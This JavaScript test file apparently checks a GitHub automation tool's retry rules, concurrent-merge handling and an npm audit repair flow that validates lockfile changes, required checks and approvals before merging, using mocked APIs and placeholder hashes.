    const mock = mockGithubApiFetch([status, 200]);
    try {
      assert.deepEqual(await testApi().get('https://api.github.com/user'), { authenticated: true });
      assert.equal(mock.calls.length, 2);
      assert.deepEqual(mock.calls.map((call) => call.method), ['GET', 'GET']);
      assert.ok(mock.calls.every((call) => call.url === 'https://api.github.com/user'));
      assert.ok(mock.calls.every((call) => call.headers.Authorization === 'Bearer fixture-owner-token'));
    } finally {
      mock.restore();
    }
  }
});

test('exhausted transient GET responses fail closed at exactly three attempts', async () => {
  const mock = mockGithubApiFetch([500, 500, 500]);
  try {
    await assert.rejects(testApi().get('/pulls/17'), /GET .*\/pulls\/17 failed \(500\)/);
    assert.equal(mock.calls.length, 3);
  } finally {
    mock.restore();
  }
});

test('unauthorized, policy and rate-limit GET failures never retry', async () => {
  for (const status of [400, 401, 403, 404, 409, 422, 429]) {
    const mock = mockGithubApiFetch([status]);
    try {
      await assert.rejects(testApi().get('/pulls/17'), (error) => error.message.includes(`failed (${status})`));
      assert.equal(mock.calls.length, 1);
    } finally {
      mock.restore();
    }
  }
});

test('mutation failures never retry even with transient HTTP 500', async () => {
  for (const method of ['POST', 'PATCH', 'PUT']) {
    const mock = mockGithubApiFetch([500]);
    try {
      await assert.rejects(testApi().request(method, 'https://api.github.com/user', { event: 'APPROVE' }), /failed \(500\)/);
      assert.equal(mock.calls.length, 1, `${method} must never be replayed`);
      assert.equal(mock.calls[0].method, method);
    } finally {
      mock.restore();
    }
  }
});

test('405 merge already in progress is narrowly recognized without replaying PUT', async () => {
  const api = testApi();
  const path = `${api.root}/pulls/88/merge`;
  assert.equal(
    isExactConcurrentMergeConflict(
      new Error(`GitHub API PUT ${path} failed (405): Merge already in progress`),
      api,
      88,
    ),
    true,
  );
  for (const error of [
    `GitHub API PUT ${path} failed (405): Method not allowed`,
    `GitHub API PUT ${path} failed (403): Merge already in progress`,
    `GitHub API POST ${path} failed (405): Merge already in progress`,
    `GitHub API PUT ${api.root}/pulls/89/merge failed (405): Merge already in progress`,
  ]) {
    assert.equal(isExactConcurrentMergeConflict(new Error(error), api, 88), false);
  }
});

test('concurrent merge resolver accepts only exact head and verified merge commit', async () => {
  const head = 'a'.repeat(40);
  const merge = 'b'.repeat(40);
  const requests = [];
  const waits = [];
  const api = {
    async get(path) {
      requests.push(path);
      if (requests.length === 1) {
        return { number: 88, head: { sha: head }, state: 'open', merged: false };
      }
      return {
        number: 88,
        head: { sha: head },
        state: 'closed',
        merged: true,
        merge_commit_sha: merge,
      };
    },
  };
  const result = await resolveConcurrentMerge(api, 88, head, {
    pause: async (ms) => waits.push(ms),
  });
  assert.deepEqual(result, { merged: true, sha: merge });
  assert.deepEqual(requests, ['/pulls/88', '/pulls/88']);
  assert.deepEqual(waits, [250]);
});

test('concurrent merge resolver defers boundedly if GitHub is still merging', async () => {
  const head = 'a'.repeat(40);
  let reads = 0;
  const waits = [];
  const api = {
    async get(path) {
      assert.equal(path, '/pulls/88');
      reads += 1;
      return { number: 88, head: { sha: head }, state: 'open', merged: false };
    },
  };
  const result = await resolveConcurrentMerge(api, 88, head, {
    pause: async (ms) => waits.push(ms),
  });
  assert.deepEqual(result, { merged: false, deferred: true });
  assert.equal(reads, 3);
  assert.deepEqual(waits, [250, 500]);
});

test('concurrent merge resolver fails closed on changed head and ambiguous terminal state', async () => {
  const head = 'a'.repeat(40);
  for (const live of [
    {
      number: 88,
      head: { sha: 'b'.repeat(40) },
      state: 'closed',
      merged: true,
      merge_commit_sha: 'c'.repeat(40),
    },
    { number: 88, head: { sha: head }, state: 'closed', merged: false },
    { number: 88, head: { sha: head }, state: 'closed', merged: true },
    {
      number: 89,
      head: { sha: head },
      state: 'closed',
      merged: true,
      merge_commit_sha: 'c'.repeat(40),
    },
  ]) {
    const api = { get: async () => live };
    await assert.rejects(
      resolveConcurrentMerge(api, 88, head, {
        pause: async () => {
          throw new Error('must not wait');
        },
      }),
      /concurrent merge resolution/,
    );
  }
  const api = { get: async () => null };
  await assert.rejects(resolveConcurrentMerge(api, 88, 'non-sha'), /bounded exact-head identity/);
});

import { planFromCheckout, reconcileAudit, validateDelta, exactRun, verifyMergedRepair } from './npm-audit-repair.mjs';

test('npm incident repair rejects unrelated, unpinned, executable or incompatible changes', () => {
  const entry = (version) => ({ version, resolved: 'https://registry.npmjs.org/ws/-/ws-' + version + '.tgz', integrity: 'sha512-' + 'A'.repeat(86) + '==' });
  const graph = (row) => ({ lockfileVersion: 3, packages: { '': {}, 'node_modules/ws': row } });
  const before = graph(entry('7.5.14'));
  const after = entry('7.5.16');
  validateDelta(before, graph(after), ['ws']);
  for (const change of [entry('8.0.0'), entry('7.5.13'), { ...after, hasInstallScript: true },
    { ...after, integrity: '' }, { ...after, resolved: 'https://invalid.example/' }]) {
    assert.throws(() => validateDelta(before, graph(change), ['ws']));
  }
  assert.throws(() => validateDelta(before, graph(after), ['glob']));
  assert.throws(() => validateDelta(before, { ...graph(after), packages: { '': {} } }, ['ws']));
});

function auditFixture() {
  const base = '1'.repeat(40), head = '2'.repeat(40), tree = '3'.repeat(40);
  const repo = { full_name: 'owner/project' };
  const bot = { login: 'github-actions[bot]', id: 41898282 };
  const branch = 'security/npm-audit-' + base;
  const pull = { number: 7, user: bot, draft: false, merged: false, state: 'open', created_at: new Date().toISOString(),
    labels: [], head: { sha: head, repo, ref: branch }, base: { sha: base, repo, ref: 'main' } };
  const state = { base, tree, pull, runs: [{ status: 'queued' }], writes: [], existing: false, ref: null, green: false, reviews: [], scan: 'failure' };
  const proof = { event: 'pull_request', actor: bot, head_sha: head, head_branch: branch, head_repository: repo, run_attempt: 1,
    pull_requests: [{ number: 7, head: pull.head, base: pull.base }] };
  const api = {
    owner: 'owner', repository: repo.full_name,
    async get(url) {
      if (url.startsWith('/commits/')) return [];
      if (url === '/git/ref/heads/main') return { object: { sha: state.base } };
      if (url === '/git/ref/heads/' + branch) {
        if (!state.ref) throw new Error('failed (404): absent');
        return { object: { sha: state.ref } };
      }
      if (url.startsWith('/actions/workflows/security.yml/runs?')) return { workflow_runs: [
        { head_sha: base, head_branch: 'main', path: '.github/workflows/security.yml', id: 8, status: 'completed', conclusion: state.scan, event: 'schedule' },
      ] };
      if (url === '/git/commits/' + base) return { tree: { sha: '4'.repeat(40) } };
      if (url === '/git/commits/' + head) return { sha: head, parents: [{ sha: base }], tree: { sha: state.tree } };
      if (url === '/pulls/7') return pull;
      throw new Error(url);
    },
    async paginate(url) {
      if (url.startsWith('/actions/runs/8/jobs')) return [{ name: 'npm audit', conclusion: 'failure',
        steps: [{ name: 'Audit npm graph at HIGH/CRITICAL severity', conclusion: 'failure' }] }];
      if (url.startsWith('/pulls?state=all')) return state.existing ? [pull] : [];
      if (url.startsWith('/actions/runs?')) {
        if (!state.green) return state.runs;
        return config.requiredWorkflows.map((item, index) => ({
          ...proof, id: 100 + index, name: item.workflow, path: '.github/workflows/' + item.file,
          status: 'completed', conclusion: state.failed ? 'failure' : 'success', run_attempt: 2,
        })).concat(state.extra || []);
      }
      if (url.includes('/attempts/2/jobs')) {
        const id = Number(url.split('/')[3]);
        return [{ run_id: id, head_sha: head, name: config.requiredWorkflows[id - 100].gate,
          status: 'completed', conclusion: 'success' }];
      }
      if (url === '/pulls/7/reviews') return state.reviews;
      throw new Error(url);
    },
    async post(url, data) {
      state.writes.push(url);
      if (url === '/git/trees') { assert.deepEqual(data.tree.map((e) => e.path), ['package.json', 'package-lock.json']); return { sha: tree }; }
      if (url === '/git/commits') return { sha: head };
      if (url === '/git/refs') { state.ref = head; return; }
      if (url === '/pulls') { state.existing = true; return pull; }
      if (url === '/pulls/7/reviews') {
        assert.equal(data.commit_id, head);
        state.reviews.push({ state: 'APPROVED', user: { login: config.ownerApprovalLogin, id: config.ownerApprovalUserId }, commit_id: head });
        return;
      }
      if (!url.endsWith('/dispatches') && url !== '/actions/runs/22/approve') throw new Error(url);
    },
    async put(url, data) {
      assert.deepEqual(data, { sha: head, merge_method: 'merge' });
      state.writes.push(url);
      state.base = '5'.repeat(40);
      return { merged: true, sha: state.base };
    },
  };
  const helpers = { verifyOwnerIdentity: async () => {} };
  const run = () => reconcileAudit({ api, ownerApi: api, config, helpers, plan: () => ({ 'package.json': '{}', 'package-lock.json': '{}' }) });
  return { run, state, head, branch, bot, repo, proof };
}

test('main audit failure without a Dependabot PR produces one repair, then waits for actual exact-head checks', async () => {
  const { state, run, proof } = auditFixture();
  state.scan = 'success';
  await run();
  assert.equal(state.writes.length, 0);
  state.scan = 'failure';
  state.runs = [{ id: 22, status: 'action_required', name: 'security', path: '.github/workflows/security.yml',
    ...proof }];
  await run();
  assert.ok(state.writes.includes('/actions/runs/22/approve'));
  assert.equal(state.reviews.length, 0);
  state.runs = [];
  state.green = true;
  await run();
  assert.equal(state.writes.filter((path) => path === '/pulls').length, 1);
  assert.equal(state.writes.filter((path) => path.endsWith('/dispatches')).length, config.requiredWorkflows.length);
  assert.ok(state.writes.includes('/pulls/7/merge'));
});

test('repair refuses tampered trees, vetoes, stale bases and failed native qualification', async () => {
  for (const mutate of [
    (s) => { s.tree = '6'.repeat(40); },
    (s) => { s.pull.labels = [{ name: 'do-not-merge' }]; },
    (s) => { s.pull.base.sha = '7'.repeat(40); },
    (s) => { s.pull.head.sha = '8'.repeat(40); },
    (s) => { s.pull.user = { id: 1 }; },
    (s) => { s.reviews = [{ state: 'CHANGES_REQUESTED' }]; },
    (s) => { s.failed = true; },
  ]) {
    const { run, state } = auditFixture();
    await run();
    state.green = true;
    mutate(state);
    await assert.rejects(run);
    assert.ok(!state.writes.includes('/pulls/7/merge'));
    assert.ok(!state.writes.includes('/pulls/7/reviews'));
  }
});

test('resume an interrupted ref publication without duplicating or reopening a repair', async () => {
  const { run, state, head } = auditFixture();
  state.ref = head;
  await run();
  assert.ok(!state.writes.includes('/git/refs'));
  assert.equal(state.writes.filter((path) => path === '/pulls').length, 1);
  state.pull.state = 'closed';
  await run();
  assert.equal(state.writes.filter((path) => path === '/pulls').length, 1);
  assert.ok(!state.writes.includes('/pulls/7/merge'));
});

test('only the trusted checkout can supply manifests, and movement aborts before resolution', () => {
  const base = 'a'.repeat(40);
  const calls = [];
  const run = (binary, args, options) => {
    assert.equal(binary, 'git');
    assert.equal(options.env.GITHUB_TOKEN, undefined);
    assert.equal(options.env.DEPENDABOT_OWNER_TOKEN, undefined);
    calls.push(args);
    return { status: 0, stdout: calls.length === 1 ? base : 'b'.repeat(40) };
  };
  assert.throws(() => planFromCheckout(base, run), /checkout moved/);
  assert.deepEqual(calls, [
    ['rev-parse', 'HEAD'],
    ['cat-file', 'blob', 'HEAD:package.json'],
    ['cat-file', 'blob', 'HEAD:package-lock.json'],
    ['rev-parse', 'HEAD'],
  ]);
  assert.throws(() => planFromCheckout(base, run), /checkout is stale/);
});

test('native qualification requires repository, association and the newest workflow', async () => {
  const { run, state, head, branch, proof, repo } = auditFixture();
  const subject = { number: 7, head, branch, base: state.base };
  const evidence = { ...proof, id: 9 };
  assert.ok(exactRun(evidence, subject, repo.full_name));
  for (const change of [{ pull_requests: [] }, { head_repository: { full_name: 'fork/project' } },
    { head_sha: 'b'.repeat(40) }, { actor: { login: 'other' } }]) {
    assert.ok(!exactRun({ ...evidence, ...change }, subject, repo.full_name));
  }
  state.green = true;
  const item = config.requiredWorkflows[0];
  state.extra = [{ ...evidence, id: 1000, path: '.github/workflows/' + item.file,
    name: item.workflow, status: 'in_progress' }];
  assert.match(await run(), /waiting for checks/);
  assert.equal(state.reviews.length, 0);
});

test('merged repair retries only missing dispatches and never accepts a missing gate', async () => {
  const base = '5'.repeat(40);
  const { bot, branch } = auditFixture();
  const pr = { number: 7, head: { ref: branch }, base: { ref: 'main' }, user: bot,
    merged_at: new Date(Date.now() - 600000).toISOString(), merge_commit_sha: base };
  const comments = [], dispatched = [];
  let runs = [];
  const api = {
    get: async (url) => url.startsWith('/commits/') ? [pr] : { object: { sha: base } },
    paginate: async (url) => {
      if (url.includes('/comments')) return comments;
      if (url.includes('/jobs')) return [];
      return runs;
    },
    post: async (url, body) => {
      if (url.endsWith('/comments')) comments.push({ user: bot, body: body.body });
      else dispatched.push(url);
    },
  };
  await verifyMergedRepair(api, config, base);
  assert.deepEqual(dispatched, config.requiredWorkflows.map(({ file }) => '/actions/workflows/' + file + '/dispatches'));
  await assert.rejects(verifyMergedRepair(api, config, base), /missing after replay/);
  const item = config.requiredWorkflows[0];
  runs = [{ id: 20, head_sha: base, head_branch: 'main', name: item.workflow, status: 'completed',
    conclusion: 'success', path: '.github/workflows/' + item.file, event: 'workflow_dispatch' }];
  await assert.rejects(verifyMergedRepair(api, config, base), /unverified post-merge/);
});

test('repair rejects unreviewed destinations and merge methods before any API call', async () => {
  const { state } = auditFixture();
  for (const change of [
    (policy) => { policy.mergeMethod = 'squash'; },
    (policy) => { policy.requiredWorkflows[0].file = 'untrusted.yml'; },
    (policy) => { policy.requiredWorkflows[0].workflow = 'unexpected'; },
    (policy) => { policy.requiredWorkflows[0].gate = 'different-gate'; },
    (policy) => { policy.requiredWorkflows.pop(); },
  ]) {
    const policy = structuredClone(config);
    change(policy);
    await assert.rejects(reconcileAudit({ config: policy }), /unreviewed repair/);
    await assert.rejects(verifyMergedRepair({}, policy, state.base), /unreviewed repair/);
  }
});
